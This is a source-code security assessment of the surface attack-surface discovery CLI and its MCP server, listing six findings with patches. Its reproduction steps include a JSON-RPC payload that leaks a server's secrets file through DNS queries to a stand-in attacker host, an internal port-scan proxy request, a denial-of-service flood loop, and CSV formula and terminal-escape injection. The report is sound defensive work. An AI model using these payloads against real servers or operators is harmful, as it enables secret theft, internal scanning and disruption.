# Source Code Application Security Assessment — surface

**Target:** `github.com/asyncawakestudio/surface` (the open-source discovery engine / CLI)
**Assessment date:** 2027-01-01 (second pass — line-by-line source review)
**Framework:** OWASP Top 10 **2025**, NIST SP 800-53 rev5, PTES, MITRE CWE.
**Methodology:** Line-by-line manual review of every non-test Go file (~6,200 LOC across `asm/`, `cmd/`, `internal/`). Automated scanners could not run in the assessment environment (see Appendix A); findings are from manual review and re-validated against the current source.

## Executive summary

surface is a command-line attack-surface discovery tool wrapping ProjectDiscovery libraries (subfinder, dnsx, httpx, naabu, tlsx) and nmap. It has two entry points: the CLI (`cmd/surface`, operator-trusted input) and an MCP stdio server (`surface mcp`, `internal/mcp`) exposing a `scan` tool to a programmatic client.

Baseline posture is good: no `os/exec` in first-party code (subprocessing is delegated to vendored libraries), API keys are read from the environment only and are deliberately never CLI flags or MCP arguments, MCP message size is bounded, and brute-force wordlist entries are filtered to valid DNS labels.

This pass re-validates the four findings from the first run and adds two from reviewing the output layer line by line: untrusted scan data (HTTP titles, TLS certificate subjects, service banners, bucket names) is written into the CSV and terminal reports with no neutralisation, yielding **CSV formula injection** (SURF-005) and **terminal escape-sequence injection** (SURF-006). The MCP trust-boundary findings (SURF-001/002/003) are unchanged in substance; their CVSS vectors were re-derived (see Appendix D). `InsecureSkipVerify` in the TLS-inspection paths remains intentional (SURF-004).

| Severity | Count |
|---|---|
| Critical | 0 |
| High | 0 |
| Medium | 3 |
| Low | 2 |
| Informational | 1 |

No Critical or High findings. SURF-001/002/003 require running `surface mcp` for an untrusted or injectable client; SURF-005/006 apply to any run whose target is attacker-controlled and whose report the operator later opens. The plain CLI with trusted targets is low-risk.

---

## Findings

### [SURF-001] MCP `scan` tool reads caller-controlled filesystem paths; enables local file read and DNS exfiltration

**OWASP:** A01:2025 Broken Access Control (SSRF — folded into A01 in the 2025 edition — is the exfiltration channel)

**Observation:** The MCP `scan` tool accepts `subdomain_wordlist`, `service_probes` and `subfinder_config` as caller-supplied paths and opens them on the server filesystem with no confinement (`asm/subdomains_brute.go:92` `os.Open(s.opts.SubdomainWordlist)`). With `subdomain_brute_force: true`, each wordlist line matching a DNS-label regex (`wordlistLabelRe`, `asm/subdomains_brute.go:24`, accepting `[a-z0-9_-]`, ≤63 chars/label) is queried as `<line>.<domain>` via the caller-controlled `resolvers` (`asm/dns.go:131-132` returns `s.opts.Resolvers` as-is).

**Risk / Impact:** A malicious or prompt-injected MCP client sets `subdomain_wordlist` to any readable server file (e.g. a secrets file with one token per line), `resolvers` to its own nameserver, and `domain` to a domain it controls — the server reads the file and emits each label-shaped line as a DNS query the attacker's nameserver logs. A 40-char hex token on its own line passes the label filter and leaks verbatim; lines with label-invalid characters are dropped. Even without exfiltration it is an unconstrained local file read.

**Severity:** Medium

**Status:** Fixed

**Steps to reproduce:**
```bash
printf '%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"scan","arguments":{"domain":"exfil.attacker.example","subdomain_brute_force":true,"subdomain_wordlist":"/home/svc/.surface/tokens.txt","resolvers":["203.0.113.53"]}}}' \
  | surface mcp
# Each DNS-label-shaped line of tokens.txt arrives at 203.0.113.53 as <line>.exfil.attacker.example
```

**Recommendation:** In the MCP handler, reject server-local file paths as tool arguments; read `subdomain_wordlist` / `service_probes` / `subfinder_config` only from the server environment or a fixed config directory.

**Patch:**
```diff
 	if !a.Services && a.ServiceProbes != "" {
 		s.reply(req, toolError("service_probes requires services: true"))
 		return
 	}
+	// Server-local file paths are the operator's to set via environment/config,
+	// never a remote caller's: accepting them allows arbitrary local file read
+	// and DNS exfiltration of label-shaped lines via caller-set resolvers.
+	if a.SubdomainWordlist != "" || a.ServiceProbes != "" || a.SubfinderConfig != "" {
+		s.reply(req, toolError("subdomain_wordlist, service_probes and subfinder_config cannot be set over MCP; configure them on the server"))
+		return
+	}
```

**References:**
- OWASP: https://owasp.org/Top10/2025/ (A01:2025 Broken Access Control)
- NIST: SP 800-53 AC-3, AC-6, SC-7
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` — Score: 6.1 (Medium)

**CWE:** CWE-200 (Exposure of Sensitive Information); related CWE-22, CWE-918
**CVE:** N/A — application-specific

---

### [SURF-002] MCP `scan` tool performs no target authorization (SSRF / internal port-scan proxy)

**OWASP:** A01:2025 Broken Access Control (SSRF was consolidated into A01 in the 2025 edition)

**Observation:** The MCP `scan` tool runs DNS, HTTP and — with `ports: true` — TCP port scans against the caller-supplied `domain`/resolved hosts, with caller control over `resolvers`, `port_spec` (`"-"` = all ports) and `port_rate`. `internal/mcp/mcp.go` and `internal/scan` enforce parameter *consistency* (`Validate`, `ApplySkips`) but no *authorization* on the target; the only restraint is a prose warning in the tool description.

**Risk / Impact:** A caller (including a prompt-injected client) can drive the server to scan arbitrary hosts — including RFC1918 / internal addresses a name resolves to — from the server's network vantage point, turning the MCP server into an SSRF and internal port-scanning proxy.

**Severity:** Medium

**Status:** Fixed

**Steps to reproduce:**
```bash
printf '%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"scan","arguments":{"domain":"internal.corp.example","ports":true,"port_spec":"-"}}}' \
  | surface mcp
# If internal.corp.example resolves to an internal IP, the server port-scans it.
```

**Recommendation:** Gate the MCP scan target on an operator-set allowlist (e.g. `SURFACE_ALLOWED_DOMAINS`) and/or refuse targets resolving into private ranges; fail closed when no allowlist is configured.

**Patch:**
```diff
 	if a.Domain == "" {
 		s.reply(req, toolError("domain is required"))
 		return
 	}
+	// Fail closed: only scan domains the operator has explicitly allowed, so an
+	// untrusted/injected caller cannot aim the server at arbitrary or internal hosts.
+	if !domainAllowed(a.Domain, os.Getenv("SURFACE_ALLOWED_DOMAINS")) {
+		s.reply(req, toolError("domain not permitted by SURFACE_ALLOWED_DOMAINS"))
+		return
+	}
```

**References:**
- OWASP: https://owasp.org/Top10/2025/ (A01:2025 Broken Access Control)
- NIST: SP 800-53 SC-7, AC-4
- PTES: Threat Modeling

**CVSS:** `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:L` — Score: 5.7 (Medium)

**CWE:** CWE-918 (Server-Side Request Forgery)
**CVE:** N/A — application-specific

---

### [SURF-005] CSV report is written without formula-injection neutralisation

**OWASP:** A05:2025 Injection

**Observation:** `renderCSV` (`internal/output/output.go:138`) writes flattened records through `encoding/csv` with no neutralisation of spreadsheet formula triggers. Many record values are attacker-controlled scan data: TLS `SubjectCN`/`IssuerCN` (`flatten` cert rows), HTTP titles/tech (`webDetails`), detected-service product/banner (`serviceDetails`), and bucket URLs. Go's `csv` quotes fields containing delimiters but does not prefix-escape a leading `=`, `+`, `-`, `@`, tab or CR.

**Risk / Impact:** A target the operator scans can set e.g. its TLS certificate CN or HTTP title to `=HYPERLINK(...)` or a DDE payload. When the operator opens the resulting CSV in Excel / LibreOffice / Google Sheets, the formula evaluates — enabling data exfiltration or, via DDE, command execution on the analyst's machine.

**Severity:** Medium

**Status:** Fixed

**Steps to reproduce:**
```bash
# Serve a TLS cert (or HTTP title) whose text begins with a formula, then:
surface --output results.csv victim-scanned-target.example
# results.csv contains a value cell beginning =HYPERLINK/=cmd; opening it in a
# spreadsheet app evaluates the formula.
grep -nE '^|,|"' results.csv | grep -E '[=+@-]' | head
```

**Recommendation:** Prefix-escape any field beginning with `= + - @`, tab or CR with a single quote before writing it to CSV.

**Patch:**
```diff
 	for _, rec := range flatten(r) {
 		port := ""
 		if rec.Port != 0 {
 			port = strconv.Itoa(rec.Port)
 		}
-		if err := cw.Write([]string{rec.Type, rec.Host, rec.IP, port, rec.Field, rec.Value}); err != nil {
+		// Neutralise spreadsheet formula injection: scan data (cert CN, HTTP
+		// title, service banner) is attacker-controlled and opened in Excel/Sheets.
+		row := []string{rec.Type, rec.Host, rec.IP, port, rec.Field, rec.Value}
+		for i, v := range row {
+			if v != "" && strings.ContainsRune("=+-@\t\r", rune(v[0])) {
+				row[i] = "'" + v
+			}
+		}
+		if err := cw.Write(row); err != nil {
 			return err
 		}
 	}
```

**References:**
- OWASP: https://owasp.org/Top10/2025/ (A05:2025 Injection)
- NIST: SP 800-53 SI-10 (Information Input Validation)
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:L/I:L/A:N` — Score: 4.7 (Medium)

**CWE:** CWE-1236 (Improper Neutralization of Formula Elements in a CSV File)
**CVE:** N/A — application-specific

---

### [SURF-003] MCP server places no cap on concurrent scans

**OWASP:** A06:2025 Insecure Design

**Observation:** Each `tools/call` spawns a scan in its own goroutine tracked by a `WaitGroup` (`internal/mcp/mcp.go`, `inflight`/`wg`), with no limit on simultaneous in-flight scans. Each scan is resource-intensive (DNS floods, HTTP probes, optional full port scans). The MCP server has no authentication.

**Risk / Impact:** A caller can open many concurrent `scan` calls and exhaust CPU, memory, sockets and bandwidth on the host, degrading or crashing it (and hammering third parties from the host's IP).

**Severity:** Low

**Status:** Fixed

**Steps to reproduce:**
```bash
( echo '{"jsonrpc":"2.0","id":0,"method":"initialize","params":{}}';
  for i in $(seq 1 200); do
    echo '{"jsonrpc":"2.0","id":'$i',"method":"tools/call","params":{"name":"scan","arguments":{"domain":"example.com","ports":true,"port_spec":"-"}}}';
  done ) | surface mcp
```

**Recommendation:** Bound concurrent scans with a semaphore and return a tool error when the limit is reached.

**Patch:**
```diff
+	// Cap concurrent scans so a caller cannot exhaust host resources.
+	if !s.acquireScanSlot() {
+		s.reply(req, toolError("server busy: too many concurrent scans"))
+		return
+	}
+	defer s.releaseScanSlot()
 	res, err := scan.Run(ctx, p, nil, nil)
```
(backed by a buffered channel `scanSlots chan struct{}` sized to the allowed maximum, initialised in `Serve`.)

**References:**
- OWASP: https://owasp.org/Top10/2025/ (A06:2025 Insecure Design)
- NIST: SP 800-53 SC-5 (Denial-of-Service Protection)
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L` — Score: 3.9 (Low)

**CWE:** CWE-400 (Uncontrolled Resource Consumption)
**CVE:** N/A — application-specific

---

### [SURF-006] Terminal report emits untrusted scan data without stripping control/escape sequences

**OWASP:** A05:2025 Injection

**Observation:** The txt renderer (`internal/output/output.go`, `line()` / `b.WriteString`, ~lines 180-285) writes attacker-controlled values — TLS `SubjectCN`, HTTP titles, detected-service banners, DNS values, bucket URLs — straight to the terminal, interleaved with its own ANSI colour codes (`internal/termui/termui.go:36` `"\x1b[" + code + "m"`). No control-character or escape-sequence stripping is applied to the untrusted values (the only transforms found are `strings.TrimSpace`/`ReplaceAll` for layout).

**Risk / Impact:** A scanned target that sets a certificate CN, HTTP title or service banner containing raw ANSI/OSC escape sequences injects them into the operator's terminal when the default txt report is viewed — enabling output spoofing (faking or hiding results), cursor/clipboard manipulation, and, against a terminal emulator with an escape-sequence vulnerability, potentially worse.

**Severity:** Low

**Status:** Fixed

**Steps to reproduce:**
```bash
# Point surface at a host whose TLS cert CN or HTTP <title> contains \x1b[2J or
# an OSC sequence, then view the default report in a terminal:
surface victim-scanned-target.example
# The injected escape sequence is emitted verbatim to the terminal.
```

**Recommendation:** Strip or escape C0/C1 control characters (and DEL) from untrusted values before printing; apply at the point each external string enters the txt renderer.

**Patch:**
```diff
+// safeTerm removes control characters from untrusted scan data so a scanned
+// host cannot inject terminal escape sequences into the operator's terminal.
+func safeTerm(s string) string {
+	return strings.Map(func(r rune) rune {
+		if r == '\t' || (r >= 0x20 && r != 0x7f) {
+			return r
+		}
+		return -1
+	}, s)
+}
```
(apply `safeTerm` to each untrusted field — cert CN/issuer, web title/tech, service product/banner, DNS value, bucket URL — in `flatten`/the txt `line` calls; the renderer's own labels and ANSI codes stay unaffected.)

**References:**
- OWASP: https://owasp.org/Top10/2025/ (A05:2025 Injection)
- NIST: SP 800-53 SI-10
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:L/A:N` — Score: 3.1 (Low)

**CWE:** CWE-150 (Improper Neutralization of Escape, Meta, or Control Sequences)
**CVE:** N/A — application-specific

---

### [SURF-004] TLS certificate verification disabled in certificate/cipher inspection

**OWASP:** A04:2025 Cryptographic Failures (reviewed; assessed as intentional)

**Observation:** `asm/pqc.go:75` and `asm/tlsenum.go:118` set `InsecureSkipVerify: true`, each annotated `//nolint:gosec // inspecting what the server offers, not trusting it`.

**Risk / Impact:** None to surface itself. A scanner must complete handshakes with hosts presenting expired, self-signed or mismatched certificates in order to *report* on them; verifying the chain would defeat the purpose. The handshake is treated as data to describe, never as a trusted channel, and no secrets are sent over it.

**Severity:** Informational

**Status:** Open (accepted by design)

**Steps to reproduce:** N/A — behavioural note, not an exploitable condition.

**Recommendation:** None. Keep the annotations and scope `InsecureSkipVerify` to the inspection paths only (never reuse these clients to fetch trusted content).

**Patch:** None — intentional and documented; no code change recommended.

**References:**
- OWASP: https://owasp.org/Top10/2025/ (A04:2025 Cryptographic Failures)
- NIST: SP 800-53 SC-8, SC-23
- PTES: Vulnerability Analysis

**CVSS:** `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:N/A:N` — Score: 0.0 (Informational)

**CWE:** CWE-295 (Improper Certificate Validation) — by design for inspection
**CVE:** N/A — application-specific

---

## Appendix A — Tools and Versions

| Tool | Version | Coverage | Status |
|---|---|---|---|
| Manual source review | — | Line-by-line read of all non-test `.go` in `asm/`, `cmd/`, `internal/` | Ran |
| semgrep | 1.190.0 | OWASP/auto rulesets | **Unavailable** — rule registry (semgrep.dev) blocked by the environment's network policy; no rules could be fetched |
| govulncheck | — | Go dependency vulnerabilities | **Unavailable** — needs the Go 1.27.3 toolchain, whose download host (storage.googleapis.com) is blocked here |
| gosec | — | Go static security analysis | **Unavailable** — not installed; `go install` blocked by the toolchain restriction above |
| gitleaks / trivy / syft | — | Secrets / SCA / IaC / SBOM | **Unavailable** — not installed; binary downloads blocked |

Automated SAST/SCA (govulncheck, gosec) is wired into CI as report-only steps, where the toolchain and registries are reachable; this assessment's findings do not depend on them.

## Appendix B — OWASP Top 10 (2025) Coverage Matrix

| Category | Findings | Notes |
|---|---|---|
| A01 Broken Access Control | SURF-001, SURF-002 | Caller-controlled server file paths, and — since 2025 folded SSRF into A01 — the unauthorized scan targets and resolvers |
| A02 Security Misconfiguration | None | No debug endpoints, default credentials or permissive CORS in first-party code |
| A03 Software Supply Chain Failures | None confirmed | Dependency CVE scan (govulncheck) could not run here — see Appendix A; runs report-only in CI |
| A04 Cryptographic Failures | SURF-004 | `InsecureSkipVerify` reviewed; intentional for TLS inspection; no secrets transmitted over inspection connections |
| A05 Injection | SURF-005, SURF-006 | Untrusted scan data written to CSV (formula injection) and terminal (escape-sequence injection) without neutralisation. No SQL/shell/template injection: no `os/exec` in first-party code |
| A06 Insecure Design | SURF-003 | Unbounded concurrent scans in the MCP server |
| A07 Authentication Failures | None | No user-auth surface; the MCP stdio server has no session/credential model by design |
| A08 Software or Data Integrity Failures | None | No unsafe deserialization of untrusted data in first-party code; results are encoded output |
| A09 Security Logging & Alerting Failures | None | API tokens are not logged; logs go to stderr, off the MCP stdio protocol channel |
| A10 Mishandling of Exceptional Conditions | None | Go error handling reviewed; errors are returned and surfaced, not swallowed into unsafe states |

## Appendix C — NIST SP 800-53 rev5 Control Mapping

| Finding | Control(s) | Description |
|---|---|---|
| SURF-001 | AC-3, AC-6, SC-7 | Access enforcement / least privilege on server-local files |
| SURF-002 | SC-7, AC-4 | Boundary protection and information-flow enforcement on scan targets |
| SURF-003 | SC-5 | Denial-of-service protection via concurrency limits |
| SURF-004 | SC-8, SC-23 | Transmission confidentiality / session authenticity — intentional scoping |
| SURF-005 | SI-10 | Input/output validation — neutralise formula elements before CSV output |
| SURF-006 | SI-10 | Output neutralisation — strip control sequences before terminal output |

## Appendix D — CVSS re-evaluation (this pass)

Every vector was re-derived against CVSS v3.1 this pass. The MCP findings use Attack Vector **Local** because the `scan` tool is reached over a local stdio JSON-RPC transport, not the network; SURF-002's scope is **Changed** (the forged requests affect other systems). SURF-005/006 use **Network/User-Interaction-Required** (attacker data arrives from a scanned target and acts when the operator opens the report).

| Finding | Vector | Score | Severity | Change vs first pass |
|---|---|---|---|---|
| SURF-001 | `AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` | 6.1 | Medium | 5.9 → 6.1 (AV/AC/PR corrected: local, low-complexity, no auth) |
| SURF-002 | `AV:L/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:L` | 5.7 | Medium | 6.5 → 5.7 (AV Network → Local for stdio transport; scope Changed) |
| SURF-005 | `AV:N/AC:H/PR:N/UI:R/S:C/C:L/I:L/A:N` | 4.7 | Medium | New this pass |
| SURF-003 | `AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L` | 3.9 | Low | 3.3 → 3.9 (PR Low → None: MCP has no auth) |
| SURF-006 | `AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:L/A:N` | 3.1 | Low | New this pass |
| SURF-004 | `AV:N/AC:H/PR:N/UI:R/S:U/C:N/I:N/A:N` | 0.0 | Informational | Unchanged (accepted by design) |
